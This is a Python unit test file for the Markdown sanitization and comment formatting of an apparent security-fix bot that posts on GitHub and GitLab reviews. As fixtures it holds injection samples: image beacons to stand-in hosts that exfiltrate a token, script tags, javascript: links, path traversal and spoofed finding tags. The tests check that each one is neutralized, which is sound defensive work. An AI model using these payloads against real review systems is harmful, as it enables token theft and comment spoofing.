# Copyright 2026 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

# Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0007
# Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0009
# Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0011
# Governing: docs/openspec/specs/tech/components/github/spec.md#req-0008
# Governing: docs/openspec/specs/tech/components/gitlab/spec.md#req-0007
# Governing: docs/openspec/specs/tech/systems/codemender-runner/spec.md#req-0001
# Governing: docs/openspec/specs/tech/systems/security-and-trust-zones/spec.md#req-0007

"""Unit tests for repohost.formatting."""

import time
import unittest

from codemender.cm import Finding
from codemender.sarif import SarifDocument
from repohost.formatting import (
    CELL_DISMISSED,
    CELL_FAILED,
    CELL_SUGGESTED,
    CELL_WORKING,
    DEFAULT_STATUS_DESCRIPTION_MAX_CHARACTERS,
    FINDING_TAG_RE,
    MAX_COMMENT_HEADER_LENGTH,
    MAX_DESCRIPTION_LENGTH,
    MAX_FINDING_TITLE_LENGTH,
    SAFE_FINDING_ID_RE,
    STICKY_SUMMARY_MARKER,
    UNTESTED_NOTE,
    VERIFY_TAG_RE,
    VerifyReplyStatus,
    close_open_fences_and_details,
    code_fence,
    contains_code_fence,
    default_render_summary,
    default_render_verify_reply,
    extract_finding_index,
    finding_tag,
    format_cell_link,
    format_downgraded_patch_summary,
    format_patch_comment,
    format_suggestion_block,
    format_suggestion_summary,
    join_blocks,
    mark_summary_finding_dismissed,
    neutralize_code_fences,
    patch_stats,
    reconstruct_finding_sarif,
    same_lines_note,
    sanitize_line,
    sanitize_markdown_cell,
    sanitize_markdown_commands_and_mentions,
    sanitize_markdown_multiline,
    split_line_segments,
    strip_markdown_images,
    terminate_open_fence,
    truncate_markdown_comment,
    truncate_status_description,
    update_fence_state,
    verify_tag,
)


class TestFormattingTagsAndFences(unittest.TestCase):
  """Tests for HTML marker tags, code fences, and inline suggestion blocks."""

  def test_finding_tag_valid_and_invalid_inputs(self) -> None:
    valid_identifiers = [
        ("  finding_123:abc.def  ", "finding_123:abc.def"),
        ("finding-001", "finding-001"),
        ("a-b-c:1.2_3", "a-b-c:1.2_3"),
    ]
    for raw_id, expected_id in valid_identifiers:
      with self.subTest(raw_id=raw_id):
        tag_text = finding_tag(raw_id)
        self.assertEqual(tag_text, f"<!-- codemender-finding:{expected_id} -->")
        finding_match = FINDING_TAG_RE.search(tag_text)
        self.assertIsNotNone(finding_match)
        assert finding_match is not None
        self.assertEqual(finding_match.group(1), expected_id)
        self.assertIsNotNone(SAFE_FINDING_ID_RE.match(expected_id))

    invalid_identifiers = [
        "",
        "   ",
        "../traversal",
        "a..b",
        "has--double-hyphen",
        "foo-->bar",
        "--leading",
        "trailing--",
        "has space",
        "has/slash",
        "has\\backslash",
        "has<angle",
        "has>angle",
        "has\nnewline",
        "has\rcarriage",
    ]
    for invalid_identifier in invalid_identifiers:
      with self.subTest(invalid_identifier=invalid_identifier):
        with self.assertRaises(ValueError):
          finding_tag(invalid_identifier)
        self.assertIsNone(
            FINDING_TAG_RE.match(
                f"<!-- codemender-finding:{invalid_identifier} -->"
            )
        )

  def test_verify_tag_valid_and_invalid_inputs(self) -> None:
    in_progress_tag = verify_tag("in-progress", "finding-001")
    self.assertEqual(
        in_progress_tag,
        "<!-- codemender-verify:in-progress finding:finding-001 -->",
    )
    for token in ("VERIFIED", "DISMISSED", "OPEN"):
      with self.subTest(token=token):
        done_tag = verify_tag("done", "finding-001", token)
        self.assertEqual(
            done_tag,
            f"<!-- codemender-verify:done finding:finding-001"
            f" status:{token} -->",
        )
        verify_match = VERIFY_TAG_RE.match(done_tag)
        self.assertIsNotNone(verify_match)
        assert verify_match is not None
        self.assertEqual(
            verify_match.groups(), ("done", "finding-001", token)
        )

    self.assertIsNone(
        VERIFY_TAG_RE.match(
            "<!-- codemender-verify:done finding:bad--id status:OPEN -->"
        )
    )

    with self.assertRaises(ValueError):
      verify_tag("unknown-state", "finding_1")
    with self.assertRaises(ValueError):
      verify_tag("done", "bad--id", "DISMISSED")
    for invalid_status in (
        "bad status",
        "bad-status",
        "bad>status",
        "bad<status",
        "bad\nstatus",
        "bad\rstatus",
    ):
      with self.subTest(invalid_status=invalid_status):
        with self.assertRaises(ValueError):
          verify_tag("done", "finding_1", invalid_status)

  def test_code_fence_and_suggestion_block_formatting(self) -> None:
    self.assertEqual(code_fence("normal code"), "```")
    self.assertEqual(code_fence("contains ``` fence"), "````")
    self.assertEqual(code_fence("contains ```` four"), "`````")

    github_block = format_suggestion_block("fixed_line = 1")
    self.assertEqual(github_block, "```suggestion\nfixed_line = 1\n```")

    fenced_block = format_suggestion_block("```python\nprint(1)\n```\n")
    self.assertEqual(
        fenced_block,
        "````suggestion\n```python\nprint(1)\n```\n````",
    )

    gitlab_range_block = format_suggestion_block(
        "line_one\nline_two\n", lines_above=2, lines_below=3
    )
    self.assertEqual(
        gitlab_range_block,
        "```suggestion:-2+3\nline_one\nline_two\n```",
    )

    with self.assertRaises(ValueError):
      format_suggestion_block("code", lines_above=-1, lines_below=0)
    with self.assertRaises(ValueError):
      format_suggestion_block("code", lines_above=0, lines_below=-2)


class TestMarkdownSanitizationAndTruncation(unittest.TestCase):
  """Tests for Markdown code-span splitting, sanitization, and truncation."""

  def test_split_line_segments_and_update_fence_state(self) -> None:
    segments, has_unclosed = split_line_segments("text `code` and ``more ` code``")
    self.assertFalse(has_unclosed)
    self.assertEqual(
        segments,
        [
            (False, "text "),
            (True, "`code`"),
            (False, " and "),
            (True, "``more ` code``"),
        ],
    )
    unclosed_segments, has_unclosed_flag = split_line_segments(
        "unmatched ` backtick"
    )
    self.assertTrue(has_unclosed_flag)
    self.assertEqual(unclosed_segments, [(False, "unmatched ` backtick")])

    disabled_segments, disabled_unclosed = split_line_segments(
        "`ignored`", allow_code_spans=False
    )
    self.assertTrue(disabled_unclosed)
    self.assertEqual(disabled_segments, [(False, "`ignored`")])

    # Inline code span with 3 backticks on one line is not a fenced block.
    delimiter, is_fence = update_fence_state("```inline`span```", "")
    self.assertEqual((delimiter, is_fence), ("", False))

    delimiter, is_fence = update_fence_state("```python", "")
    self.assertEqual((delimiter, is_fence), ("```", True))
    delimiter, is_fence = update_fence_state("~~~", delimiter)
    self.assertEqual((delimiter, is_fence), ("```", True))
    delimiter, is_fence = update_fence_state("````", delimiter)
    self.assertEqual((delimiter, is_fence), ("", True))

  def test_sanitize_markdown_commands_and_mentions(self) -> None:
    raw_markdown = "\n".join([
        "/approve",
        " > /assign @reviewer",
        "Contact @security_team or user@example.com or `/quick_action @user`.",
        "```",
        "/inside_fence @ignored",
        "```",
        "~~~ exploit ~~~",
        "/approve",
    ])
    sanitized_markdown = sanitize_markdown_commands_and_mentions(raw_markdown)
    self.assertEqual(
        sanitized_markdown,
        "\n".join([
            "&#47;approve",
            " > &#47;assign &#64;reviewer",
            "Contact &#64;security_team or user@example.com or `/quick_action @user`.",
            "```",
            "/inside_fence @ignored",
            "```",
            "~~~ exploit ~~~",
            "&#47;approve",
        ]),
    )
    self.assertEqual(
        sanitize_markdown_commands_and_mentions("benign\r/approve\r\n@admin"),
        "benign\n&#47;approve\n&#64;admin",
    )
    div_payload = "\n".join([
        "<div>",
        "```",
        "</div>",
        "",
        "/approve",
        "@alice",
        "```",
    ])
    sanitized_div = sanitize_markdown_commands_and_mentions(div_payload)
    self.assertIn("&#47;approve", sanitized_div)
    self.assertIn("&#64;alice", sanitized_div)

  def test_close_open_fences_and_details_and_terminate_open_fence(self) -> None:
    unclosed_markdown = (
        "<details><summary>Info</summary>\n"
        "```python\n"
        "value = 1"
    )
    closed_all = close_open_fences_and_details(
        unclosed_markdown, close_details=True
    )
    self.assertEqual(
        closed_all,
        f"{unclosed_markdown}\n```\n</details>",
    )
    closed_fence_only = terminate_open_fence(unclosed_markdown)
    self.assertEqual(
        closed_fence_only,
        f"{unclosed_markdown}\n```",
    )

  def test_truncate_markdown_comment_and_status_description(self) -> None:
    truncation_notice = "\n\n---\n*Truncated*"
    short_markdown = f"{STICKY_SUMMARY_MARKER}\nShort summary"
    self.assertEqual(
        truncate_markdown_comment(
            short_markdown,
            maximum_characters=200,
            truncation_notice=truncation_notice,
        ),
        short_markdown,
    )

    long_markdown = (
        f"{STICKY_SUMMARY_MARKER}\n"
        "<details><summary>Details</summary>\n"
        "```python\n"
        + ("line = 1234567890\n" * 30)
        + "```\n</details>"
    )
    truncated_markdown = truncate_markdown_comment(
        long_markdown,
        maximum_characters=180,
        truncation_notice=truncation_notice,
        close_details=True,
    )
    self.assertLessEqual(len(truncated_markdown), 180)
    self.assertTrue(
        truncated_markdown.startswith(f"{STICKY_SUMMARY_MARKER}\n")
    )
    self.assertTrue(
        truncated_markdown.endswith(f"\n```\n</details>{truncation_notice}")
    )

    self.assertEqual(DEFAULT_STATUS_DESCRIPTION_MAX_CHARACTERS, 140)
    self.assertEqual(truncate_status_description(None), "")
    self.assertEqual(truncate_status_description("ok"), "ok")
    long_description = "x" * 150
    truncated_description = truncate_status_description(long_description)
    self.assertEqual(len(truncated_description), 140)
    self.assertTrue(truncated_description.endswith("..."))
    self.assertEqual(truncate_status_description("abcdef", 3), "abc")


class TestPatchAndOverlapFormatting(unittest.TestCase):
  """Tests for patch stats, fallback patch comments, and overlap notes."""

  def test_sanitize_line_join_blocks_and_patch_stats(self) -> None:
    self.assertEqual(sanitize_line("  hello \n  world  "), "hello world")
    self.assertEqual(sanitize_line("abcdef", limit=4), "abc…")
    self.assertEqual(
        join_blocks("<!-- tag -->", "Header", ["Para 1", "", "Para 2"]),
        "<!-- tag -->\nHeader\n\nPara 1\n\nPara 2",
    )

    sample_patch = (
        "diff --git a/a.py b/a.py\n"
        "--- a/a.py\n"
        "+++ b/a.py\n"
        "@@ -1,2 +1,3 @@\n"
        "-old_line\n"
        "+new_line_1\n"
        "+new_line_2\n"
    )
    self.assertEqual(patch_stats(sample_patch), (1, 2, 1))

  def test_format_patch_comment_collapsible_and_non_collapsible(self) -> None:
    tag_marker = finding_tag("finding_1")
    sample_patch = (
        "diff --git a/app.py b/app.py\n"
        "@@ -1 +1 @@\n"
        "-old\r\n"
        "+new\r\n"
    )
    github_comment = format_patch_comment(
        tag=tag_marker,
        header="**Finding 1**",
        reason="Outside diff range.",
        patch=sample_patch,
        notes=[UNTESTED_NOTE],
        artifacts_url="https://github.com/org/repo/actions/runs/1",
    )
    self.assertIn("<details><summary>Show the fix (1 file, +1 \u22121)</summary>", github_comment)
    self.assertIn("checkout of this PR's branch", github_comment)
    self.assertIn(
        "[workflow run's artifacts](https://github.com/org/repo/actions/runs/1)",
        github_comment,
    )
    self.assertIn("Windows line endings", github_comment)
    self.assertTrue(github_comment.endswith("</details>"))

    non_collapsible_comment = format_patch_comment(
        tag=tag_marker,
        header="**Finding 1**",
        reason="Outside diff range.",
        patch="diff --git a/app.py b/app.py\n@@ -1 +1 @@\n-old\n+new\n",
        collapsible=False,
        change_noun="MR",
        artifacts_label="pipeline job artifacts",
    )
    self.assertNotIn("<details>", non_collapsible_comment)
    self.assertNotIn("</details>", non_collapsible_comment)
    self.assertIn(
        "**Show the fix (1 file, +1 \u22121)**", non_collapsible_comment
    )
    self.assertIn("checkout of this MR's branch", non_collapsible_comment)

    oversized_patch = (
        "diff --git a/app.py b/app.py\n@@ -1,50 +1,50 @@\n"
        + ("+added_line = 'abcdef1234567890'\n" * 60)
    )
    trimmed_comment = format_patch_comment(
        tag=tag_marker,
        header="**Finding 1**",
        reason="Outside diff.",
        patch=oversized_patch,
        maximum_characters=600,
    )
    self.assertLessEqual(len(trimmed_comment), 600)
    self.assertIn("This fix is too long for a comment", trimmed_comment)

  def test_format_patch_comment_preserves_paragraphs_and_warnings(self) -> None:
    tag_marker = finding_tag("finding_1")
    long_trace = "Data Flow Trace: " + ("detail " * 200)
    overlap_warning = same_lines_note([(4, "https://example.com/c/4")])
    multi_paragraph_summary = (
        f"Fix for CWE-78: OS Command Injection.\n\n"
        f"{long_trace}\n\n"
        f"{UNTESTED_NOTE}\n\n"
        f"{overlap_warning}"
    )
    comment = format_patch_comment(
        tag=tag_marker,
        header="Finding `finding_1`",
        reason=multi_paragraph_summary,
        patch="diff --git a/app.py b/app.py\n@@ -1 +1 @@\n-old\n+new\n",
    )
    self.assertIn(
        "Fix for CWE-78: OS Command Injection.\n\nData Flow Trace:",
        comment,
    )
    self.assertIn(f"…\n\n{UNTESTED_NOTE}\n\n{overlap_warning}", comment)

  def test_same_lines_note_single_and_multiple(self) -> None:
    single_note = same_lines_note([(2, "https://example.com/c/2")])
    self.assertEqual(
        single_note,
        "This fix changes the same lines as the fix for [finding 2]"
        "(https://example.com/c/2). Commit only one of them; CodeMender"
        " checks the other finding again on the next push.",
    )
    multiple_note = same_lines_note(
        [(1, ""), (3, "https://example.com/c/3")]
    )
    self.assertEqual(
        multiple_note,
        "This fix changes the same lines as the fixes for finding 1 and"
        " [finding 3](https://example.com/c/3). Commit only one of them;"
        " CodeMender checks the other findings again on the next push.",
    )


class TestSanitizeMarkdown(unittest.TestCase):
  """Tests for Markdown cell and image sanitization helpers."""

  def test_empty_input_returns_empty(self) -> None:
    self.assertEqual(sanitize_markdown_cell(""), "")

  def test_escapes_pipes_idempotently(self) -> None:
    self.assertEqual(sanitize_markdown_cell("table | break"), r"table \| break")
    # Odd-backslash-safe pipe escaping (idempotent on already-escaped pipes).
    self.assertEqual(sanitize_markdown_cell(r"a \| b"), r"a \| b")
    self.assertEqual(sanitize_markdown_cell(r"a \\| b"), r"a \\\| b")
    self.assertEqual(sanitize_markdown_cell(r"a \\\| b"), r"a \\\| b")

  def test_neutralizes_leading_slash_commands(self) -> None:
    self.assertEqual(sanitize_markdown_cell("/close"), "&#47;close")
    self.assertEqual(
        sanitize_markdown_cell("Rule-01\n/approve\n/merge"),
        "Rule-01 &#47;approve &#47;merge",
    )
    self.assertEqual(
        sanitize_markdown_cell("vuln.py\r\n/close"),
        "vuln.py &#47;close",
    )

  def test_neutralizes_mentions_while_preserving_emails(self) -> None:
    # REQ-0007.2: Escapes @mentions while preserving email addresses.
    self.assertEqual(sanitize_markdown_cell("@admin"), "&#64;admin")
    self.assertEqual(
        sanitize_markdown_cell("Rule-02\n@admin"),
        "Rule-02 &#64;admin",
    )
    self.assertEqual(
        sanitize_markdown_cell("Review by @admin"),
        "Review by &#64;admin",
    )
    self.assertEqual(
        sanitize_markdown_cell("user@example.com"),
        "user@example.com",
    )
    self.assertEqual(
        sanitize_markdown_cell("Contact user@example.com or @sec_team"),
        "Contact user@example.com or &#64;sec_team",
    )
    self.assertEqual(
        sanitize_markdown_cell("/assign @alice and @bob_1"),
        "&#47;assign &#64;alice and &#64;bob_1",
    )

  def test_strips_markdown_images(self) -> None:
    # REQ-0007 / CWE-74: Neutralizes inline, reference, nested & consecutive-!
    # markdown images.
    cases = [
        (
            "prefix ![img](https://evil.example/ssrf.png) suffix",
            "prefix  suffix",
        ),
        (
            "prefix ![alt](https://evil.example/a(b).png) suffix",
            "prefix  suffix",
        ),
        ("prefix ![alt][ref-id] suffix", "prefix  suffix"),
        ("prefix ![alt]\n[ref-id] suffix", "prefix  suffix"),
        ("prefix ![ref] suffix", "prefix  suffix"),
        ("prefix !![exfil](https://evil.example/x) end", "prefix  end"),
        ("prefix !![exfil] suffix", "prefix  suffix"),
        ("unclosed ![image", "unclosed [image"),
        ("unclosed !![image", "unclosed [image"),
    ]
    for raw, expected in cases:
      with self.subTest(raw=raw):
        self.assertEqual(sanitize_markdown_cell(raw), expected)

  def test_escapes_raw_html(self) -> None:
    self.assertEqual(
        sanitize_markdown_cell(
            "prefix <script>alert(1)</script> <img src=x> suffix"
        ),
        "prefix &lt;script&gt;alert(1)&lt;/script&gt; &lt;img src=x&gt; suffix",
    )

  def test_idempotent_and_composable_with_command_mention_sanitizer(
      self,
  ) -> None:
    for sample in (
        "/approve @admin",
        r"\@admin",
        r"a \| b",
        r"a \\| b",
        "Review @sec_team and /label ~bug",
    ):
      with self.subTest(sample=sample):
        once = sanitize_markdown_cell(sample)
        self.assertEqual(sanitize_markdown_cell(once), once)
        self.assertEqual(sanitize_markdown_commands_and_mentions(once), once)

  def test_strip_markdown_images_linear_time_worst_case(self) -> None:
    adversarial = "![[a]" * 50_000
    start = time.monotonic()
    cleaned = strip_markdown_images(adversarial)
    elapsed = time.monotonic() - start
    self.assertLess(elapsed, 2.0)
    self.assertNotIn("![", cleaned)


class TestWorkflowFormatting(unittest.TestCase):
  """Tests for Workflow summary tables, cells, and verify reply comments."""

  def test_default_render_summary(self) -> None:
    # Clean scan
    clean_summary = default_render_summary([])
    self.assertIn(STICKY_SUMMARY_MARKER, clean_summary)
    self.assertIn("No security findings detected", clean_summary)

    # Error summary
    error_summary = default_render_summary(
        [], error="Execution | failed\n/abort"
    )
    self.assertIn("❌ **CodeMender scan failed.**", error_summary)
    self.assertIn(r"Execution \| failed &#47;abort", error_summary)

    # CWE-74: Image and HTML injection in error summary
    error_img = default_render_summary(
        [],
        error=(
            "Failed: ![leak](https://attacker.example/exfil?token=123)"
            " <img src=x>"
        ),
    )
    self.assertIn("❌ **CodeMender scan failed.**", error_img)
    self.assertNotIn("![leak]", error_img)
    self.assertNotIn("attacker.example", error_img)
    self.assertIn("&lt;img src=x&gt;", error_img)

    # Findings summary preserves both Rule and Finding columns
    finding = Finding(
        finding_id="find-1",
        rule_id="CWE-79",
        level="error",
        severity="HIGH",
        message="XSS",
        file_path="app/web.py",
        start_line=42,
    )
    summary = default_render_summary([finding], {"find-1": "Fixed"})
    self.assertIn(
        "| Finding ID | Severity | Rule | Finding | Location | Fix Status |",
        summary,
    )
    self.assertIn(
        "| find-1 | High | CWE-79 | XSS | app/web.py:42 | Fixed |", summary
    )

    # REQ-0009.1: Default status uses CELL_WORKING when omitted
    default_status_summary = default_render_summary([finding])
    self.assertIn(
        f"| find-1 | High | CWE-79 | XSS | app/web.py:42 | {CELL_WORKING} |",
        default_status_summary,
    )

    # Error alongside findings preserves the findings table below the error
    second = Finding(
        finding_id="find-2",
        rule_id="CWE-89",
        level="warning",
        message="SQLi",
        file_path="app/db.py",
        start_line=12,
    )
    partial_err_summary = default_render_summary(
        [finding, second],
        {
            "find-1": f"[{CELL_SUGGESTED}](https://example.com/c1)",
            "find-2": CELL_FAILED,
        },
        error="Run was cancelled or interrupted.",
    )
    self.assertIn("## CodeMender Scan Summary", partial_err_summary)
    self.assertIn("❌ **CodeMender scan failed.**", partial_err_summary)
    self.assertIn("Run was cancelled or interrupted.", partial_err_summary)
    self.assertIn(
        f"| find-1 | High | CWE-79 | XSS | app/web.py:42"
        f" | [{CELL_SUGGESTED}](https://example.com/c1) |",
        partial_err_summary,
    )
    self.assertIn(
        f"| find-2 | Not reported | CWE-89 | SQLi | app/db.py:12"
        f" | {CELL_FAILED} |",
        partial_err_summary,
    )
    self.assertLess(
        partial_err_summary.index("❌ **CodeMender scan failed.**"),
        partial_err_summary.index("| Finding ID |"),
    )

  def test_default_render_summary_comment_header_placement_and_sanitization(
      self,
  ) -> None:
    finding = Finding(
        finding_id="find-1",
        rule_id="CWE-79",
        level="error",
        severity="HIGH",
        message="XSS",
        file_path="app/web.py",
        start_line=42,
    )

    # Whitespace-only or image-only header leaves output identical to omitted.
    self.assertEqual(
        default_render_summary([finding], comment_header="   \n\t  "),
        default_render_summary([finding]),
    )
    self.assertEqual(
        default_render_summary(
            [finding],
            comment_header="![pixel](https://evil.example/track.png)",
        ),
        default_render_summary([finding]),
    )

    # Findings scan: marker on line 1, header after heading and before table.
    header_text = (
        "Automated security pilot — see [docs](https://example.com/sec).\n\n"
        "- Review findings before merge."
    )
    rendered = default_render_summary(
        [finding], {"find-1": CELL_SUGGESTED}, comment_header=header_text
    )
    self.assertTrue(rendered.startswith(f"{STICKY_SUMMARY_MARKER}\n"))
    self.assertLess(
        rendered.index("## CodeMender Scan Summary"),
        rendered.index("Automated security pilot"),
    )
    self.assertLess(
        rendered.index("- Review findings before merge."),
        rendered.index("| Finding ID |"),
    )

    # Clean scan and error scan preserve marker on line 1 and include header.
    clean_with_header = default_render_summary(
        [], comment_header="Pilot banner"
    )
    self.assertTrue(clean_with_header.startswith(f"{STICKY_SUMMARY_MARKER}\n"))
    self.assertLess(
        clean_with_header.index("Pilot banner"),
        clean_with_header.index("✅ **No security findings detected.**"),
    )
    err_with_header = default_render_summary(
        [], error="Scan timed out", comment_header="Pilot banner"
    )
    self.assertTrue(err_with_header.startswith(f"{STICKY_SUMMARY_MARKER}\n"))
    self.assertLess(
        err_with_header.index("Pilot banner"),
        err_with_header.index("❌ **CodeMender scan failed.**"),
    )

    # Injection payloads in header are sanitized and cannot spoof table rows.
    malicious_header = (
        "<!-- codemender-finding:fake --> <script>alert(1)</script>\n"
        "![exfil](https://evil.example/p.png)\n"
        "```suggestion\nmalicious()\n```\n"
        "/approve @org-team\n"
        "| find-1 | High | CWE-79 | Spoof | app/web.py:42 | Fixed |"
    )
    safe_rendered = default_render_summary(
        [finding], {"find-1": CELL_SUGGESTED}, comment_header=malicious_header
    )
    self.assertNotIn("<script>", safe_rendered)
    self.assertNotIn("<!-- codemender-finding:fake -->", safe_rendered)
    self.assertIn("&lt;script&gt;", safe_rendered)
    self.assertNotIn("![exfil]", safe_rendered)
    self.assertNotIn("evil.example", safe_rendered)
    self.assertNotIn("```suggestion", safe_rendered)
    self.assertIn("&#47;approve &#64;org-team", safe_rendered)
    self.assertIn(r"\| find-1 \| High \|", safe_rendered)

    # Dismissal updates and SARIF reconstruction still target the real table.
    dismissed = mark_summary_finding_dismissed(safe_rendered, "find-1")
    self.assertIsNotNone(dismissed)
    assert dismissed is not None
    self.assertIn(f"| find-1 | High | CWE-79 | XSS | app/web.py:42 | {CELL_DISMISSED} |", dismissed)
    self.assertIn(r"\| find-1 \| High \|", dismissed)
    reconstructed = reconstruct_finding_sarif("find-1", sticky_body=safe_rendered)
    self.assertEqual(reconstructed["runs"][0]["results"][0]["ruleId"], "CWE-79")
    self.assertEqual(
        reconstructed["runs"][0]["results"][0]["message"]["text"], "XSS"
    )

    # Oversized header is bounded to MAX_COMMENT_HEADER_LENGTH before escaping.
    long_header = "H" * (MAX_COMMENT_HEADER_LENGTH + 300)
    bounded = default_render_summary([finding], comment_header=long_header)
    expected_prefix = "H" * (MAX_COMMENT_HEADER_LENGTH - 1) + "…"
    self.assertIn(f"\n\n{expected_prefix}\n\n| Finding ID |", bounded)
    self.assertNotIn("H" * MAX_COMMENT_HEADER_LENGTH, bounded)

  def test_workflow_markdown_helpers(self) -> None:
    self.assertTrue(contains_code_fence("before ```python\nx\n```"))
    self.assertTrue(contains_code_fence("~~~diff"))
    self.assertFalse(contains_code_fence("inline `code` and ``pair``"))
    self.assertNotIn("```", neutralize_code_fences("```suggestion"))
    self.assertNotIn("~~~", neutralize_code_fences("~~~~"))

    multiline = sanitize_markdown_multiline(
        "Intro\n\n![beacon]\n(https://evil.example/a.png)\n"
        "Body\n\n- item 1\n/approve\n@team\n```py\n"
    )
    self.assertEqual(
        multiline,
        "Intro\n\nBody\n\n- item 1\n&#47;approve\n&#64;team\n` ` `py",
    )
    self.assertEqual(sanitize_markdown_multiline(""), "")

    self.assertEqual(
        format_cell_link(CELL_SUGGESTED, "https://example.com/pr/1#c1"),
        f"[{CELL_SUGGESTED}](https://example.com/pr/1#c1)",
    )
    for unsafe_url in (
        None,
        "",
        "javascript:alert(1)",
        "https://example.com/a(b)",
        "https://example.com/a|b",
        "https://example.com/a\nb",
    ):
      with self.subTest(unsafe_url=unsafe_url):
        self.assertEqual(
            format_cell_link(CELL_SUGGESTED, unsafe_url), CELL_SUGGESTED
        )

    finding = Finding(
        finding_id="find-1",
        rule_id="CWE-78|```",
        level="error",
        message="Command injection\n\nDetails:\n- tainted arg\n/close",
        file_path="app.py",
        start_line=10,
    )
    sugg_summary = format_suggestion_summary(
        finding, overlap_note="Overlap note."
    )
    self.assertIn("Fix for CWE-78\\|", sugg_summary)
    self.assertNotIn("```", sugg_summary)
    self.assertIn("Details:\n- tainted arg\n&#47;close", sugg_summary)
    self.assertIn(UNTESTED_NOTE, sugg_summary)
    self.assertIn("Overlap note.", sugg_summary)
    self.assertEqual(
        format_suggestion_summary(None), f"Fix\n\n{UNTESTED_NOTE}"
    )

    patch_summary = format_downgraded_patch_summary(
        finding,
        "code fence ``` markers",
        overlap_note="Overlap note.",
    )
    self.assertIn("Fix for CWE-78\\|", patch_summary)
    self.assertIn("Command injection.", patch_summary)
    self.assertNotIn("```", patch_summary)
    self.assertIn("Suggestion was downgraded to plain comment", patch_summary)
    self.assertIn(UNTESTED_NOTE, patch_summary)
    self.assertIn("Overlap note.", patch_summary)

  def test_default_render_summary_truncation_bounds(self) -> None:
    # REQ-0007.4: Error bounded to MAX_DESCRIPTION_LENGTH with ellipsis
    long_error = "E" * (MAX_DESCRIPTION_LENGTH + 250)
    error_summary = default_render_summary([], error=long_error)
    expected_error = "E" * (MAX_DESCRIPTION_LENGTH - 1) + "…"
    self.assertIn(f"\n\n{expected_error}\n", error_summary)
    self.assertNotIn("E" * MAX_DESCRIPTION_LENGTH, error_summary)

    exact_error = "X" * MAX_DESCRIPTION_LENGTH
    exact_summary = default_render_summary([], error=exact_error)
    self.assertIn(f"\n\n{exact_error}\n", exact_summary)
    self.assertNotIn("…", exact_summary)

    # REQ-0007.4: Finding title and rule bounded to MAX_FINDING_TITLE_LENGTH
    long_title_finding = Finding(
        finding_id="f-title",
        rule_id="CWE-89",
        title="T" * (MAX_FINDING_TITLE_LENGTH + 40),
        level="error",
        file_path="db.py",
        start_line=7,
    )
    long_rule_finding = Finding(
        finding_id="f-rule",
        rule_id="R" * (MAX_FINDING_TITLE_LENGTH + 40),
        level="warning",
        file_path="api.py",
        start_line=9,
    )
    exact_rule_finding = Finding(
        finding_id="f-exact",
        rule_id="Q" * MAX_FINDING_TITLE_LENGTH,
        level="note",
        file_path="ok.py",
        start_line=1,
    )
    # Truncating raw text before escaping never splits an HTML entity.
    entity_boundary_finding = Finding(
        finding_id="f-ent",
        rule_id="CWE-79",
        title="A" * (MAX_FINDING_TITLE_LENGTH - 2) + "<script>",
        level="error",
        file_path="ui.py",
        start_line=3,
    )
    summary = default_render_summary([
        long_title_finding,
        long_rule_finding,
        exact_rule_finding,
        entity_boundary_finding,
    ])
    expected_title = "T" * (MAX_FINDING_TITLE_LENGTH - 1) + "…"
    expected_rule = "R" * (MAX_FINDING_TITLE_LENGTH - 1) + "…"
    self.assertIn(
        f"| f-title | Not reported | CWE-89 | {expected_title} | db.py:7"
        f" | {CELL_WORKING} |",
        summary,
    )
    self.assertIn(
        f"| f-rule | Not reported | {expected_rule} | — | api.py:9"
        f" | {CELL_WORKING} |",
        summary,
    )
    self.assertIn(
        f"| f-exact | Not reported | {'Q' * MAX_FINDING_TITLE_LENGTH} | —"
        f" | ok.py:1 | {CELL_WORKING} |",
        summary,
    )
    expected_ent = "A" * (MAX_FINDING_TITLE_LENGTH - 2) + "&lt;…"
    self.assertIn(
        f"| f-ent | Not reported | CWE-79 | {expected_ent} | ui.py:3"
        f" | {CELL_WORKING} |",
        summary,
    )

  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0011
  def test_default_render_summary_severity_labels(self) -> None:
    for severity, label in (
        ("CRITICAL", "Critical"),
        ("HIGH", "High"),
        ("MEDIUM", "Medium"),
        ("LOW", "Low"),
        ("high", "High"),
        ("", "Not reported"),
        ("  ", "Not reported"),
    ):
      with self.subTest(severity=severity):
        summary = default_render_summary([
            Finding(
                finding_id="sev-1",
                rule_id="CWE-79",
                level="error",
                severity=severity,
                message="XSS",
                file_path="app/web.py",
                start_line=4,
            )
        ])
        self.assertIn(
            f"| sev-1 | {label} | CWE-79 | XSS | app/web.py:4"
            f" | {CELL_WORKING} |",
            summary,
        )
        self.assertNotIn("| error |", summary)

  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0011
  def test_default_render_summary_from_cm_sarif(self) -> None:
    def result(score: str | None, uri: str) -> dict[str, object]:
      entry: dict[str, object] = {
          "ruleId": "CWE-79",
          "level": "error",
          "message": {"text": "XSS"},
          "locations": [{
              "physicalLocation": {
                  "artifactLocation": {"uri": uri},
                  "region": {"startLine": 1},
              }
          }],
      }
      if score is not None:
        entry["properties"] = {"security-severity": score}
      return entry

    report = SarifDocument.from_dict({
        "version": "2.1.0",
        "runs": [{
            "tool": {
                "driver": {
                    "name": "CodeMender",
                    "rules": [{
                        "id": "CWE-79",
                        "properties": {"security-severity": "9.0"},
                    }],
                }
            },
            "results": [
                result("9.0", "a.ts"),
                result("7.5", "b.ts"),
                result("5.0", "c.ts"),
                result("2.0", "d.ts"),
                result(None, "e.ts"),
            ],
        }],
    })
    summary = default_render_summary(report.to_findings())
    severities = [
        line.split(" | ")[1]
        for line in summary.splitlines()
        if line.startswith("| ") and line.endswith(f"{CELL_WORKING} |")
    ]
    self.assertEqual(
        severities, ["Critical", "High", "Medium", "Low", "Not reported"]
    )

  def test_default_render_verify_reply(self) -> None:
    self.assertIn(
        "is verifying",
        default_render_verify_reply("f1", VerifyReplyStatus.IN_PROGRESS),
    )

    # DISMISSED = refuted / not exploitable; proposed fix can be disregarded
    dismissed_plain = default_render_verify_reply(
        "f1", VerifyReplyStatus.DISMISSED
    )
    self.assertIn("Dismissed", dismissed_plain)
